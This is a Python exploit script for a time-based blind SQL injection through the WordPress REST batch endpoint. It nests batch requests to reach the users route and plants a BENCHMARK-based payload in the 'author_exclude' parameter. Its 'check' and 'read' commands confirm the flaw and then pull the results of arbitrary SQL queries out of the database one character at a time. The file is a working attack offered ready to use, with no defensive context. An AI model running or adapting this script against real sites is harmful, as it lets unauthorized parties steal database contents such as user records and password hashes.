#!/usr/bin/env python3
import json
import time
import statistics
import argparse
import urllib.request
import urllib.parse
import urllib.error

# =========================
# HTTP CLIENT
# =========================

class Response:
    def __init__(self, status, elapsed, body):
        self.status = status
        self.elapsed = elapsed
        self.body = body

    def json(self):
        return json.loads(self.body)


class BatchClient:
    def __init__(self, base_url, timeout=30):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout

    @property
    def endpoint(self):
        return f"{self.base_url}/wp-json/batch/v1"

    def post(self, payload):
        req = urllib.request.Request(
            self.endpoint,
            data=json.dumps(payload).encode(),
            method="POST",
            headers={"Content-Type": "application/json"},
        )
        start = time.time()
        try:
            resp = urllib.request.urlopen(req, timeout=self.timeout)
            body = resp.read().decode()
            return Response(resp.status, time.time() - start, body)
        except urllib.error.HTTPError as e:
            return Response(e.code, time.time() - start, e.read().decode())

    def inject(self, payload):
        return self.post(self._payload(payload))

    def _payload(self, author_not_in):
        inner = {
            "requests": [
                {"method": "POST", "path": "///"},
                {
                    "method": "GET",
                    "path": "/wp/v2/users?author_exclude="
                    + urllib.parse.quote(author_not_in),
                },
                {"method": "GET", "path": "/wp/v2/posts"},
            ]
        }

        return {
            "requests": [
                {"method": "POST", "path": "///"},
                {"method": "POST", "path": "/wp/v2/posts", "body": inner},
                {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
            ]
        }


# =========================
# BLIND SQLi
# =========================

class BlindSQLi:
    def __init__(self, client, benchmark=5000000, threshold=3.0):
        self.client = client
        self.benchmark = benchmark
        self.threshold = threshold
        self.requests = 0

    def _payload(self, cond):
        return f"0) OR IF(({cond}),BENCHMARK({self.benchmark},MD5(1)),0)-- -"

    def _baseline_payload(self):
        return f"0) OR IF(1=2,BENCHMARK({self.benchmark},MD5(1)),0)-- -"

    def _measure(self, payload):
        return self.client.inject(payload).elapsed

    def _true(self, cond):
        self.requests += 1
        base = self._measure(self._baseline_payload())
        test = self._measure(self._payload(cond))
        delta = test - base
        print(f"[{self.requests}] Δ={delta:.2f}s")
        return delta > self.threshold

    def extract(self, expr, max_len=32):
        result = ""
        for pos in range(1, max_len + 1):
            probe = f"ASCII(SUBSTRING(({expr}),{pos},1))"

            if not self._true(f"{probe}>0"):
                break

            low, high = 32, 126
            while low < high:
                mid = (low + high) // 2
                if self._true(f"{probe}>{mid}"):
                    low = mid + 1
                else:
                    high = mid

            result += chr(low)
            print(f"[+] {result}")

        return result


# =========================
# COMMANDS
# =========================

def cmd_check(url):
    client = BatchClient(url)

    resp = client.post({"requests": []})
    if resp.status != 207:
        print("[-] not vulnerable (no batch)")
        return

    print("[+] batch endpoint ok")

    sqli = BlindSQLi(client)
    base = sqli._measure(sqli._baseline_payload())
    test = sqli._measure(sqli._payload("1=1"))

    if test - base > sqli.threshold:
        print("[+] SQLi confirmed")
    else:
        print("[-] no timing diff")


def cmd_read(url, query):
    client = BatchClient(url)
    sqli = BlindSQLi(client)
    print("[*] extracting...")
    result = sqli.extract(query)
    print("[+] result:", result)


# =========================
# MAIN
# =========================

def main():
    p = argparse.ArgumentParser()
    sub = p.add_subparsers(dest="cmd", required=True)

    c1 = sub.add_parser("check")
    c1.add_argument("url")

    c2 = sub.add_parser("read")
    c2.add_argument("url")
    c2.add_argument("--query", default="SELECT @@version")

    args = p.parse_args()

    if args.cmd == "check":
        cmd_check(args.url)
    elif args.cmd == "read":
        cmd_read(args.url, args.query)


if __name__ == "__main__":
    main()
